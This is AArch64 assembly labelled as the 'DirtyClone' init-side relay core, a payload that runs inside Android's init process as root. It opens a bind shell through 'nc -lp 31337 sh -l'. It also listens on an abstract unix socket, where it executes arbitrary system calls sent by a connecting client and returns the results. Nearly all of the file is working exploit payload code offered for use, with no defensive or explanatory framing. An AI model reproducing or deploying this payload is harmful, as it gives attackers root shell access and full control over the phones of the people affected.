/*
 * DirtyClone init-side relay core (AArch64, position independent).
 * Trimmed to fit under 688 bytes: SELinux domain switch and PATH env removed.
 * The @dfi_init relay still runs in init context (uid 0, PID 1).
 */
    .arch armv8-a
    .text
    .global dc_core_start
    .global dc_core_end

dc_core_start:
    b       dc_code

dc_name:
    .byte   0                       /* abstract namespace */
    .asciz  "dfi_init"
    .balign 4

dc_sh_path:
    .asciz  "/system/bin/sh"
    .balign 4
dc_sh_c:
    .asciz  "-c"
    .balign 4
dc_shell_cmd:
    .asciz  "nc -lp 31337 sh -l"
    .balign 4

dc_code:
    mov     x8, #174                /* __NR_getuid */
    svc     #0
    cbnz    w0, dc_out

    mov     x8, #178                /* __NR_gettid */
    svc     #0
    cmp     w0, #1
    b.ne    dc_out

    /* Bind a one-shot mutex before forking. */
    mov     x0, #1                  /* AF_UNIX */
    mov     x1, #1                  /* SOCK_STREAM; no CLOEXEC */
    mov     x2, xzr
    mov     x8, #198                /* __NR_socket */
    svc     #0
    tbnz    x0, #63, dc_out
    mov     x14, x0
    sub     sp, sp, #32
    mov     w9, #1                  /* AF_UNIX */
    strh    w9, [sp]
    adr     x9, dc_name
    ldr     x10, [x9]
    stur    x10, [sp, #2]
    ldr     x10, [x9, #8]
    stur    x10, [sp, #10]
    mov     x0, x14
    mov     x1, sp
    mov     x2, #11                 /* 2 + 1 + 8 */
    mov     x8, #200                /* __NR_bind */
    svc     #0
    add     sp, sp, #32
    tbnz    x0, #63, dc_out
    mov     x0, x14
    mov     x1, #4
    mov     x8, #201                /* __NR_listen */
    svc     #0
    tbnz    x0, #63, dc_out

    mov     x0, #0x11               /* SIGCHLD */
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #220                /* __NR_clone */
    svc     #0
    cbnz    w0, dc_out              /* parent resumes after child exec */

dc_shell_worker:
    sub     sp, sp, #64

    /* No SELinux domain switch, no groups setup, no PATH env.
     * execve("/system/bin/sh", ["sh","-c","nc -lp 31337 sh -l"], NULL) */
    adr     x9, dc_sh_path
    str     x9, [sp]
    adr     x9, dc_sh_c
    str     x9, [sp, #8]
    adr     x9, dc_shell_cmd
    str     x9, [sp, #16]
    str     xzr, [sp, #24]
    adr     x0, dc_sh_path
    mov     x1, sp
    mov     x2, xzr                  /* envp = NULL */
    mov     x8, #221                /* __NR_execve */
    svc     #0
    mov     x0, #127
    mov     x8, #93
    svc     #0

dc_relay_worker:
    sub     sp, sp, #64

dc_accept:
    mov     x0, x14
    mov     x1, xzr
    mov     x2, xzr
    mov     x8, #202                /* __NR_accept */
    svc     #0
    tbnz    x0, #63, dc_accept
    mov     x15, x0

    mov     x0, #17
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #220
    svc     #0
    cbnz    w0, dc_close_conn

    sub     sp, sp, #4096

dc_read_page:
    mov     x16, xzr
dc_read_more:
    mov     x0, x15
    add     x1, sp, x16
    mov     x2, #4096
    sub     x2, x2, x16
    mov     x8, #63                 /* __NR_read */
    svc     #0
    cmp     x0, #1
    b.lt    dc_child_exit
    add     x16, x16, x0
    cmp     x16, #4096
    b.lt    dc_read_more

    ldr     x8, [sp]
    ldr     x0, [sp, #8]
    ldr     x1, [sp, #16]
    ldr     x2, [sp, #24]
    ldr     x3, [sp, #32]
    ldr     x4, [sp, #40]
    ldr     x5, [sp, #48]
    ldr     w6, [sp, #56]
    add     x7, sp, #64

    tbz     w6, #0, 1f
    add     x0, x7, x0
1:  tbz     w6, #1, 2f
    add     x1, x7, x1
2:  tbz     w6, #2, 3f
    add     x2, x7, x2
3:  tbz     w6, #3, 4f
    add     x3, x7, x3
4:  tbz     w6, #4, 5f
    add     x4, x7, x4
5:
    svc     #0
    str     x0, [sp]
    mov     w9, #0xD1
    strb    w9, [sp, #60]

    tbz     w6, #7, dc_write_page
    b       dc_child_exit

dc_write_page:
    mov     x16, xzr
dc_write_more:
    mov     x0, x15
    add     x1, sp, x16
    mov     x2, #4096
    sub     x2, x2, x16
    mov     x8, #64                 /* __NR_write */
    svc     #0
    cmp     x0, #1
    b.lt    dc_child_exit
    add     x16, x16, x0
    cmp     x16, #4096
    b.lt    dc_write_more
    b       dc_read_page

dc_child_exit:
    mov     x0, x15
    mov     x8, #57                 /* __NR_close */
    svc     #0
    mov     x0, xzr
    mov     x8, #93                 /* __NR_exit */
    svc     #0

dc_close_conn:
    mov     x0, x15
    mov     x8, #57
    svc     #0
    b       dc_accept

dc_out:

dc_core_end:
    .balign 4
